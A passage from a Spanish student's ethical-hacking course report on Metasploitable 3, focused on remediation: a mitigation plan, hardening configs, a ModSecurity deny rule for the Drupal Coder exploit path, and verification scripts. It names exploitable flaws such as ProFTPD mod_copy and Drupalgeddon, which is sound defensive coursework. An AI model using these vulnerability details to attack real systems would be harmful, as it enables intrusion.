Ciphers aes256-gcm@openssh.com,aes128-gcm@openssh.com,aes256-ctr,aes192-ctr,aes128-ctr

# MACs seguros
MACs hmac-sha2-512,hmac-sha2-256

# Key Exchange Algorithms
KexAlgorithms curve25519-sha256,curve25519-sha256@libssh.org,diffie-hellman-group-exchange-sha256

# Host Keys
HostKey /etc/ssh/ssh_host_ed25519_key
HostKey /etc/ssh/ssh_host_rsa_key

# Authentication
PermitRootLogin no
PubkeyAuthentication yes
PasswordAuthentication no
PermitEmptyPasswords no
ChallengeResponseAuthentication no

# Security
MaxAuthTries 3
MaxSessions 2
LoginGraceTime 30

# Logging
SyslogFacility AUTH
LogLevel VERBOSE
```

---

## 🛡️ PLAN DE REMEDIACIÓN PRIORIZADO

### Fase 1: CRÍTICA (Inmediata - 0-48 horas)

| Prioridad | Acción | CVSS | Esfuerzo |
|-----------|--------|------|----------|
| 🔴 P0 | Deshabilitar ProFTPD mod_copy | 9.8 | Bajo |
| 🔴 P0 | Deshabilitar módulo Drupal Coder | 10.0 | Bajo |
| 🔴 P0 | Parchear Drupal SQLi (Drupalgeddon) | 7.5 | Bajo |
| 🔴 P0 | Planificar migración Ubuntu 14.04 | 10.0 | Alto |
| 🟠 P1 | Deshabilitar cifrados SSL/TLS débiles | 7.5 | Medio |

**Script de mitigación inmediata:**
```bash
#!/bin/bash
# emergency_mitigation_meta3.sh

echo "🚨 EJECUTANDO MITIGACIONES DE EMERGENCIA - Metasploitable 3"

# 1. ProFTPD
echo "[1] Deteniendo ProFTPD..."
sudo systemctl stop proftpd 2>/dev/null
sudo systemctl disable proftpd 2>/dev/null
sudo iptables -A INPUT -p tcp --dport 21 -j DROP

# 2. Drupal Coder Module
echo "[2] Deshabilitando módulo Drupal Coder..."
if [ -d "/var/www/html/sites/all/modules/coder" ]; then
    sudo mv /var/www/html/sites/all/modules/coder /var/www/html/sites/all/modules/coder.disabled
fi

# 3. Actualizar Drupal (si es posible)
echo "[3] Intentando actualizar Drupal..."
cd /var/www/html
if command -v drush &> /dev/null; then
    drush up drupal -y
fi

# 4. SSL/TLS Hardening básico
echo "[4] Configurando SSL/TLS..."
if [ -f "/etc/apache2/mods-enabled/ssl.conf" ]; then
    sudo cp /etc/apache2/mods-enabled/ssl.conf /etc/apache2/mods-enabled/ssl.conf.bak
    sudo sed -i 's/SSLProtocol all/SSLProtocol all -SSLv2 -SSLv3 -TLSv1 -TLSv1.1/' /etc/apache2/mods-enabled/ssl.conf
    sudo systemctl restart apache2
fi

# 5. Persistir reglas firewall
sudo netfilter-persistent save 2>/dev/null || iptables-save > /etc/iptables/rules.v4

echo "✅ MITIGACIONES CRÍTICAS APLICADAS"
echo "⚠️  URGENTE: Planificar migración de Ubuntu 14.04 EOL"
```

### Fase 2: ALTA (48-72 horas)

| Prioridad | Acción | Complejidad |
|-----------|--------|-------------|
| 🟠 P1 | Instalar certificado SSL válido (Let's Encrypt) | Baja |
| 🟠 P1 | Actualizar OpenSSH (Terrapin) | Baja |
| 🟠 P1 | Hardening completo Apache/Nginx | Media |
| 🟠 P1 | Revisar logs y buscar indicadores de compromiso | Media |
| 🟠 P1 | Implementar WAF (ModSecurity) | Alta |

### Fase 3: MEDIA (1-2 semanas)

- Migración completa a Ubuntu 24.04 LTS
- Actualizar stack LAMP/LEMP completo
- Implementar monitorización (Wazuh/OSSEC)
- Configurar Fail2Ban
- Auditoría de código Drupal
- Implementar CSP y security headers

### Fase 4: BAJA (2-4 semanas)

- Implementar IDS/IPS (Suricata)
- Configurar backup automatizado
- Documentación de infraestructura
- Plan de respuesta a incidentes
- Capacitación del equipo
- Certificación ISO 27001

---

## 📊 COMPARACIÓN CON METASPLOITABLE 2

| Aspecto | Metasploitable 2 | Metasploitable 3 | Observaciones |
|---------|------------------|------------------|---------------|
| **SO Base** | Ubuntu 8.04 (2008) | Ubuntu 14.04 (2014) | Meta 3 más moderno pero también EOL |
| **Total Vulns** | 237 (OpenVAS) / 156 (Nessus) | 75 (Nessus) | Meta 2 más vulnerable cuantitativamente |
| **CVSS Máximo** | 10.0 (vsftpd backdoor) | 10.0 (Ubuntu EOL, Drupal RCE) | Ambos críticos |
| **Vectores Principales** | Servicios legacy (FTP, IRC, Samba) | Aplicaciones web (Drupal, ProFTPD) | Meta 3 más realista |
| **Explotabilidad** | Muy alta (backdoors) | Alta (RCE web) | Meta 2 más fácil de explotar |
| **Realismo** | Bajo (laboratorio) | Medio (similar a apps desactualizadas) | Meta 3 más educativo |

### Conclusión Comparativa

**Metasploitable 2:**
- Diseñado para aprender exploits clásicos
- Vulnerabilidades obvias y fáciles de explotar
- Servicios legacy raramente vistos hoy
- Excelente para principiantes

**Metasploitable 3:**
- Vulnerabilidades más modernas y realistas
- Enfoque en aplicaciones web (Drupal)
- Menos vulnerabilidades pero más complejas
- Mejor para práctica intermedia-avanzada
- Más similar a escenarios reales

---

## 🔒 RECOMENDACIONES GENERALES DE HARDENING

### 1. Gestión de Vulnerabilidades Continua

```bash
# Implementar pipeline de escaneo automatizado
# .gitlab-ci.yml

security_scan:
  stage: security
  image: tenableofficial/nessus_scanner
  script:
    - nessuscli scan new --name "Production Scan" --targets $CI_ENVIRONMENT_URL
    - nessuscli scan launch --name "Production Scan"
    - nessuscli scan wait --name "Production Scan"
    - nessuscli scan export --name "Production Scan" --format json > scan_results.json
    - python3 analyze_results.py scan_results.json
  artifacts:
    reports:
      vulnerabilities: scan_results.json
  only:
    - schedules
```

### 2. Web Application Firewall (ModSecurity)

```bash
# Instalar ModSecurity
sudo apt-get install libapache2-mod-security2 -y

# Activar módulo
sudo a2enmod security2
sudo systemctl restart apache2

# Configurar OWASP Core Rule Set
cd /etc/modsecurity
sudo git clone https://github.com/coreruleset/coreruleset.git
sudo cp coreruleset/crs-setup.conf.example /etc/modsecurity/crs-setup.conf
sudo cp coreruleset/rules/*.conf /etc/modsecurity/

# Activar reglas
sudo nano /etc/apache2/mods-enabled/security2.conf
```

```apache
<IfModule security2_module>
    SecRuleEngine On
    SecRequestBodyAccess On
    SecResponseBodyAccess Off

    # CRS
    Include /etc/modsecurity/crs-setup.conf
    Include /etc/modsecurity/rules/*.conf

    # Logging
    SecAuditEngine RelevantOnly
    SecAuditLog /var/log/apache2/modsec_audit.log

    # Drupal specific rules
    SecRule REQUEST_URI "coder_upgrade\.run\.php" "id:1001,deny,status:403,log"
</IfModule>
```

### 3. Endpoint Detection and Response (Wazuh)

```bash
# Instalar agente Wazuh
curl -so wazuh-agent.deb https://packages.wazuh.com/4.x/apt/pool/main/w/wazuh-agent/wazuh-agent_4.7.0-1_amd64.deb
sudo WAZUH_MANAGER='10.0.0.2' WAZUH_AGENT_NAME='metasploitable3' dpkg -i wazuh-agent.deb
sudo systemctl daemon-reload
sudo systemctl enable wazuh-agent
sudo systemctl start wazuh-agent
```

```xml
<!-- /var/ossec/etc/ossec.conf -->
<ossec_config>
  <syscheck>
    <frequency>7200</frequency>
    <directories check_all="yes">/var/www/html</directories>
    <directories check_all="yes">/etc/apache2</directories>
    <alert_new_files>yes</alert_new_files>
  </syscheck>

  <localfile>
    <log_format>apache</log_format>
    <location>/var/log/apache2/access.log</location>
  </localfile>

  <localfile>
    <log_format>apache</log_format>
    <location>/var/log/apache2/error.log</location>
  </localfile>
</ossec_config>
```

### 4. Backup y Disaster Recovery

```bash
#!/bin/bash
# backup_metasploitable3.sh

BACKUP_DIR="/backup/meta3"
DATE=$(date +%Y%m%d_%H%M%S)

# Backup web files
tar -czf $BACKUP_DIR/web_$DATE.tar.gz /var/www/html

# Backup databases
mysqldump --all-databases | gzip > $BACKUP_DIR/mysql_$DATE.sql.gz

# Backup configuraciones
tar -czf $BACKUP_DIR/configs_$DATE.tar.gz /etc/apache2 /etc/ssh /etc/mysql

# Retener solo últimos 7 días
find $BACKUP_DIR -name "*.tar.gz" -mtime +7 -delete
find $BACKUP_DIR -name "*.sql.gz" -mtime +7 -delete
```

---

## 📈 MÉTRICAS Y KPIs DE SEGURIDAD

### Estado Actual (Pre-Remediación)

| Métrica | Valor | Objetivo | Status |
|---------|-------|----------|--------|
| **Vulnerabilidades Críticas** | 3 | 0 | 🔴 |
| **Vulnerabilidades Altas** | 2 | < 2 | 🟡 |
| **CVSS Promedio** | 7.2 | < 4.0 | 🔴 |
| **Sistema Operativo** | Ubuntu 14.04 EOL | LTS actual | 🔴 |
| **Aplicaciones Desactualizadas** | 5+ | 0 | 🔴 |
| **Configuraciones SSL/TLS** | F (inseguro) | A+ | 🔴 |
| **Cumplimiento PCI-DSS** | No cumple | Cumplimiento | 🔴 |

### Objetivos Post-Remediación

```
✅ 0 vulnerabilidades críticas
✅ < 2 vulnerabilidades altas
✅ CVSS promedio < 3.5
✅ Sistema operativo con soporte actual
✅ Todas las aplicaciones actualizadas
✅ SSL Labs: A+ rating
✅ Monitorización 24/7 con Wazuh
✅ WAF activo con OWASP CRS
```

---

## 🎓 CONCLUSIONES Y APRENDIZAJES

### Conclusiones Técnicas

1. **Metasploitable 3 presenta vulnerabilidades más realistas** que Metasploitable 2, centradas en aplicaciones web modernas (Drupal) en lugar de servicios legacy.

2. **El sistema operativo EOL (Ubuntu 14.04) es la vulnerabilidad más crítica** ya que afecta toda la base del sistema y no tiene remediación técnica más allá de la migración.

3. **Las vulnerabilidades de aplicaciones web** (Drupal RCE, SQLi) son vectores primarios de ataque en entornos reales y requieren gestión de parches disciplinada.

4. **La configuración SSL/TLS débil es común** en sistemas legacy y representa un riesgo significativo para confidencialidad de datos.

5. **La remediación efectiva requiere** no solo parches técnicos sino también:
   - Proceso de gestión de vulnerabilidades
   - Monitorización continua
   - Respuesta a incidentes
   - Capacitación del equipo

### Habilidades Desarrolladas

- ✅ **Análisis de resultados de Nessus Professional**
- ✅ **Priorización basada en CVSS, VPR y EPSS**
- ✅ **Documentación técnica de vulnerabilidades web**
- ✅ **Conocimiento de cadenas de explotación (ProFTPD → RCE)**
- ✅ **Hardening de SSL/TLS y Apache**
- ✅ **Remediación de vulnerabilidades Drupal**
- ✅ **Planificación de migraciones de SO**

### Lecciones Aprendidas

**❌ Errores Comunes:**
- Posponer actualizaciones de seguridad
- Usar SO/aplicaciones sin soporte
- Certificados autofirmados en producción
- Módulos de desarrollo activos en producción
- Configuraciones SSL/TLS por defecto

**✅ Mejores Prácticas:**
- Escaneos de vulnerabilidades periódicos
- Patch management estructurado
- Principio de menor privilegio
- Defense in depth (múltiples capas)
- Monitorización y logging centralizados
- Respuesta rápida a vulnerabilidades críticas

---

## 📚 REFERENCIAS Y RECURSOS

### Bases de Datos de Vulnerabilidades
- [NVD - National Vulnerability Database](https://nvd.nist.gov/)
- [CVE - Common Vulnerabilities and Exposures](https://cve.mitre.org/)
- [Exploit-DB](https://www.exploit-db.com/)
- [Rapid7 Vulnerability Database](https://www.rapid7.com/db/)

### Drupal Security
- [Drupal Security Advisories](https://www.drupal.org/security)
- [Drupalgeddon Analysis](https://www.drupal.org/SA-CORE-2014-005)
- [Drupal Security Best Practices](https://www.drupal.org/docs/security-in-drupal)

### SSL/TLS Testing
- [SSL Labs](https://www.ssllabs.com/ssltest/)
- [testssl.sh](https://github.com/drwetter/testssl.sh)
- [Mozilla SSL Configuration Generator](https://ssl-config.mozilla.org/)

### Frameworks
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [PTES](http://www.pentest-standard.org/)
- [NIST Cybersecurity Framework](https://www.nist.gov/cyberframework)

### Herramientas
- [Nessus Professional](https://www.tenable.com/products/nessus)
- [Metasploit Framework](https://www.metasploit.com/)
- [ModSecurity + OWASP CRS](https://coreruleset.org/)
- [Wazuh SIEM](https://wazuh.com/)

---

## 📄 ANEXOS

### Anexo A: Script de Verificación Post-Remediación

```bash
#!/bin/bash
# post_remediation_check_meta3.sh

echo "🔍 VERIFICACIÓN POST-REMEDIACIÓN - Metasploitable 3"
echo "======================================================"

PASSED=0
FAILED=0

# Check 1: Ubuntu version
echo -e "\n[1] Verificando versión Ubuntu..."
UBUNTU_VERSION=$(lsb_release -rs)
if [ "$UBUNTU_VERSION" != "14.04" ]; then
    echo "✅ Ubuntu actualizado a $UBUNTU_VERSION"
    ((PASSED++))
else
    echo "❌ Ubuntu 14.04 EOL TODAVÍA EN USO"
    ((FAILED++))
fi

# Check 2: ProFTPD
echo -e "\n[2] Verificando ProFTPD..."
if ! systemctl is-active --quiet proftpd; then
    echo "✅ ProFTPD detenido correctamente"
    ((PASSED++))
else
    echo "❌ ProFTPD TODAVÍA ACTIVO"
    ((FAILED++))
fi

# Check 3: Drupal Coder
echo -e "\n[3] Verificando módulo Drupal Coder..."
if [ ! -d "/var/www/html/sites/all/modules/coder" ]; then
    echo "✅ Módulo Coder removido/deshabilitado"
    ((PASSED++))
else
    echo "❌ Módulo Coder TODAVÍA PRESENTE"
    ((FAILED++))
fi

# Check 4: Drupal version
echo -e "\n[4] Verificando versión Drupal..."
if command -v drush &> /dev/null; then
    DRUPAL_VERSION=$(drush status | grep "Drupal version" | awk '{print $4}')
    if [[ "$DRUPAL_VERSION" > "7.32" ]]; then
        echo "✅ Drupal actualizado a $DRUPAL_VERSION"
        ((PASSED++))
    else
        echo "❌ Drupal vulnerable: $DRUPAL_VERSION"
        ((FAILED++))
    fi
else
    echo "⚠️  drush no disponible, verificar manualmente"
fi

# Check 5: SSL/TLS
echo -e "\n[5] Verificando SSL/TLS..."
if command -v openssl &> /dev/null; then
    TLS10=$(echo | timeout 2 openssl s_client -connect localhost:443 -tls1 2>&1 | grep -c "Cipher is")
    if [ "$TLS10" -eq 0 ]; then
        echo "✅ TLS 1.0 deshabilitado"
        ((PASSED++))
    else
        echo "❌ TLS 1.0 AÚN HABILITADO"
        ((FAILED++))
    fi
fi

# Check 6: SSH version
echo -e "\n[6] Verificando versión OpenSSH..."
SSH_VERSION=$(ssh -V 2>&1 | awk '{print $1}' | cut -d'_' -f2)
if [[ "$SSH_VERSION" > "9.6" ]]; then
    echo "✅ OpenSSH actualizado a $SSH_VERSION (Terrapin parcheado)"
    ((PASSED++))
else
    echo "⚠️  OpenSSH $SSH_VERSION (considerar actualizar >= 9.6)"
fi

# Check 7: Firewall
echo -e "\n[7] Verificando firewall..."
if sudo iptables -L INPUT -n | grep -q "DROP.*tcp dpt:21"; then
    echo "✅ Puerto FTP bloqueado en firewall"
    ((PASSED++))
else
    echo "❌ Puerto FTP NO bloqueado"
    ((FAILED++))
fi

# Summary
echo -e "\n======================================================"
echo "RESUMEN: $PASSED controles pasados, $FAILED fallidos"
if [ $FAILED -eq 0 ]; then
    echo "✅ Sistema remediado correctamente"
    exit 0
else
    echo "❌ Remediación incompleta - revisar controles fallidos"
    exit 1
fi
```

### Anexo B: Configuración Completa Apache Hardened

```apache
# /etc/apache2/conf-enabled/security.conf
# Configuración de seguridad completa

# Hide version information
ServerTokens Prod
ServerSignature Off
TraceEnable Off

# Security headers
Header always set X-Frame-Options "SAMEORIGIN"
Header always set X-Content-Type-Options "nosniff"
Header always set X-XSS-Protection "1; mode=block"
Header always set Referrer-Policy "strict-origin-when-cross-origin"
Header always set Permissions-Policy "geolocation=(), microphone=(), camera=()"

# HSTS (if using HTTPS)
<IfModule mod_ssl.c>
    Header always set Strict-Transport-Security "max-age=63072000; includeSubDomains; preload"
</IfModule>

# Content Security Policy
Header always set Content-Security-Policy "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; font-src 'self'; connect-src 'self'; frame-ancestors 'none';"

# Disable directory listing
<Directory />
    Options -Indexes
    AllowOverride None
    Require all denied
</Directory>

# Limit request size (10MB)
LimitRequestBody 10485760

# Timeout settings
Timeout 60
KeepAliveTimeout 5

# Disable unused HTTP methods
<LimitExcept GET POST HEAD>
    Require all denied
</LimitExcept>

# Hide .git directories
<DirectoryMatch "\.git">
    Require all denied
</DirectoryMatch>

# Protect sensitive files
<FilesMatch "^\.">
    Require all denied
</FilesMatch>

<FilesMatch "(composer\.json|composer\.lock|package\.json|\.env|\.yml)$">
    Require all denied
</FilesMatch>
```

---

## ✍️ FIRMA Y APROBACIÓN

**Documento elaborado por:**
- **Nombre:** Adrian CE
- **Rol:** Analista de Seguridad / Estudiante ASIR
- **Centro:** IES Alixar
- **Fecha:** 18 de Diciembre de 2025

**Revisado por:**
- **Instructor:** [Nombre del Profesor]
- **Asignatura:** Hacking Ético y Pruebas de Penetración

---

**Clasificación:** CONFIDENCIAL - SOLO USO ACADÉMICO
**Versión:** 1.0
**Última actualización:** 2025-12-18

---

*Este informe ha sido elaborado con fines exclusivamente educativos en el marco del módulo de Hacking Ético. Todas las pruebas se realizaron en entornos controlados de laboratorio (Metasploitable 3). Queda prohibida la aplicación de estas técnicas fuera de entornos autorizados.*
